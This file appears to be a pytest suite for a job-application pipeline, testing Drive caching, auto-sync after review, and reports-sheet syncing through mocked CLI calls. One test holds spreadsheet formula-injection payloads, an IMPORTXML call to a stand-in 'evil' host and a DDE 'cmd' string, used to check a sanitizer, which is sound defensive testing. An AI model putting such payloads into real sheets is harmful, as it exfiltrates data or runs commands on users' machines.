"""Tests for Drive-native caching, auto-sync on Phase B2 pass, and QA Leadership Reports sync."""

from __future__ import annotations

import json
from pathlib import Path

from src.config import EXAMPLE_CONFIG_PATH, REPO_ROOT, load_config
from src.gdrive_client import GoogleDriveClient, format_report_tab_name, sanitize_sheet_cell
from src.llm_router import LLMRouter
from src.pipeline import run_generate, run_review, run_sync
from src.state_db import StateDB


def test_format_report_tab_name():
    assert format_report_tab_name("2026-12-14") == "Dec 14, 2026"
    assert format_report_tab_name("2026-12-04") == "Dec 4, 2026"


def test_sanitize_sheet_cell_blocks_formula_injection():
    assert sanitize_sheet_cell("=IMPORTXML(\"http://evil\", \"//a\")").startswith("'=")
    assert sanitize_sheet_cell("+1+1").startswith("'+")
    assert sanitize_sheet_cell("-cmd|'/C calc'!A0").startswith("'-")
    assert sanitize_sheet_cell("@SUM(A1:A2)").startswith("'@")
    assert sanitize_sheet_cell("Principal Test Architect") == "Principal Test Architect"


def test_drive_native_fetch_uses_mtime_cache(tmp_path: Path, monkeypatch):
    cfg = load_config(EXAMPLE_CONFIG_PATH)
    cfg.app.dry_run = False
    cfg.google_drive.drive_native = True
    cfg.google_drive.drive_cache_dir = str(tmp_path / "drive_cache")
    monkeypatch.setenv("GDRIVE_MASTER_CV_ID", "drive-cv-123")

    calls: list[list[str]] = []
    sample_cv = REPO_ROOT / "examples" / "sample_master_cv.docx"

    def fake_run_cli(self, cmd: list[str]) -> str:
        calls.append(cmd)
        if cmd[:3] == ["gdrive", "readonly", "info"]:
            return json.dumps({"id": "drive-cv-123", "modifiedTime": "2026-12-14T10:00:00Z", "name": "Master.docx"})
        if cmd[:3] == ["gdrive", "readonly", "download"]:
            out_path = Path(cmd[cmd.index("--out") + 1])
            out_path.write_bytes(sample_cv.read_bytes())
            return "ok"
        return "{}"

    monkeypatch.setattr(GoogleDriveClient, "_run_cli", fake_run_cli)
    client = GoogleDriveClient(cfg, dry_run=False)

    # First fetch downloads from Drive
    p1 = client.fetch_master_cv()
    assert p1.exists()
    assert sum(1 for c in calls if c[:3] == ["gdrive", "readonly", "download"]) == 1

    # Second fetch with identical modifiedTime hits local cache without re-downloading
    p2 = client.fetch_master_cv()
    assert p2 == p1
    assert sum(1 for c in calls if c[:3] == ["gdrive", "readonly", "download"]) == 1


def test_auto_sync_and_reports_workbook_sync(tmp_path: Path, monkeypatch):
    cfg = load_config(EXAMPLE_CONFIG_PATH)
    cfg.app.dry_run = True
    cfg.storage.staging_dir = str(tmp_path / "staging")
    cfg.google_drive.auto_sync_on_pass = True
    cfg.google_drive.sync_reports_workbook = True

    db = StateDB(tmp_path / "state.db")
    router = LLMRouter(cfg, db=db, dry_run=True)
    drive = GoogleDriveClient(cfg, dry_run=True)

    jid, _ = db.upsert_job(
        {
            "company": "DriveNative Corp",
            "title": "Test Architect",
            "portal": "direct_ats",
            "work_mode": "Remote",
            "status": "approved",
            "fit_score": 8.6,
            "jd_text": "Playwright CI/CD OpenTelemetry.",
        }
    )
    run_generate(job_id=jid, cfg=cfg, db=db, router=router, drive=drive)
    rev = run_review(job_id=jid, cfg=cfg, db=db, router=router, drive=drive)
    assert rev["passed"] is True
    assert rev["auto_sync"] is not None
    assert rev["auto_sync"]["tracker"]["synced"] is True
    assert rev["auto_sync"]["reports"]["synced"] is True
    assert rev["auto_sync"]["reports"]["tracker_sync_tab"] == "Tracker Sync"

    job = db.get_job(jid)
    assert job is not None
    assert job["status"] == "synced"
    assert job["tracker_synced"] is True


def test_reports_workbook_batch_writes_live_mode(tmp_path: Path, monkeypatch):
    cfg = load_config(EXAMPLE_CONFIG_PATH)
    cfg.app.dry_run = False
    monkeypatch.setenv("GSHEET_REPORTS_ID", "reports-sheet-xyz")

    executed_cmds: list[list[str]] = []
    batch_payloads: list[object] = []

    def fake_run_cli(self, cmd: list[str]) -> str:
        executed_cmds.append(cmd)
        if cmd[:3] == ["gsheets", "readonly", "list-sheets"]:
            return json.dumps([{"id": 0, "title": "Dashboard"}, {"id": 1, "title": "Tracker Sync"}])
        if cmd[:3] == ["gsheets", "readonly", "read"]:
            if "Tracker Sync" in cmd[4]:
                return json.dumps([["Job Title", "Company", "Location / Details", "Portal", "Application Status", "Date Logged / Applied", "Review Summary & Fit", "Action Items"]])
            if "Report Template" in cmd[4]:
                return json.dumps([["Company Name", "Job Title", "Location / Work Mode", "Source", "Salary Range", "Posting Date", "Direct Application Link", "Key Qualifications & Verification Flags", "Application Status (Live Tracker Sync)"]])
            return json.dumps([["Company Name", "Job Title"]])
        if cmd[:3] == ["gsheets", "mutate", "batch"]:
            payload_file = Path(cmd[cmd.index("-f") + 1])
            batch_payloads.append(json.loads(payload_file.read_text(encoding="utf-8")))
            return "{}"
        return "{}"

    monkeypatch.setattr(GoogleDriveClient, "_run_cli", fake_run_cli)
    client = GoogleDriveClient(cfg, dry_run=False)
    res = client.sync_reports_workbook(
        {
            "title": "Test Architect",
            "company": "Acme Corp",
            "location": "Remote",
            "work_mode": "Remote",
            "portal": "linkedin",
            "url": "https://example.com/job/1",
            "fit_score": 8.5,
            "status": "ready_to_sync",
        },
        "job_applications/2026-12-14/Acme_Corp/",
    )
    assert res["synced"] is True
    assert any(c[:3] == ["gsheets", "mutate", "add-sheet"] for c in executed_cmds)
    assert len(batch_payloads) >= 2
    # Confirm live INDEX/FILTER formula is preserved in Daily tab col I
    daily_write = batch_payloads[-1][0]["data"][0]
    assert "=IF(A2=" in daily_write[-1]
    assert "'Tracker Sync'!$E$2:$E$200" in daily_write[-1]


def test_sync_supports_applied_status(tmp_path: Path):
    cfg = load_config(EXAMPLE_CONFIG_PATH)
    cfg.app.dry_run = True
    cfg.storage.staging_dir = str(tmp_path / "staging")
    db = StateDB(tmp_path / "applied.db")
    router = LLMRouter(cfg, db=db, dry_run=True)
    drive = GoogleDriveClient(cfg, dry_run=True)

    jid, _ = db.upsert_job(
        {"company": "ApplyCorp", "title": "QA Lead", "portal": "linkedin", "status": "approved", "jd_text": "Playwright"}
    )
    run_generate(job_id=jid, cfg=cfg, db=db, router=router, drive=drive)
    run_review(job_id=jid, cfg=cfg, db=db, router=router, drive=drive)
    db.update_job_fields(jid, status="applied")
    sync_res = run_sync(job_id=jid, cfg=cfg, db=db, drive=drive)
    assert sync_res["tracker"]["row"][4] == "Applied"
    assert db.get_job(jid)["status"] == "applied"
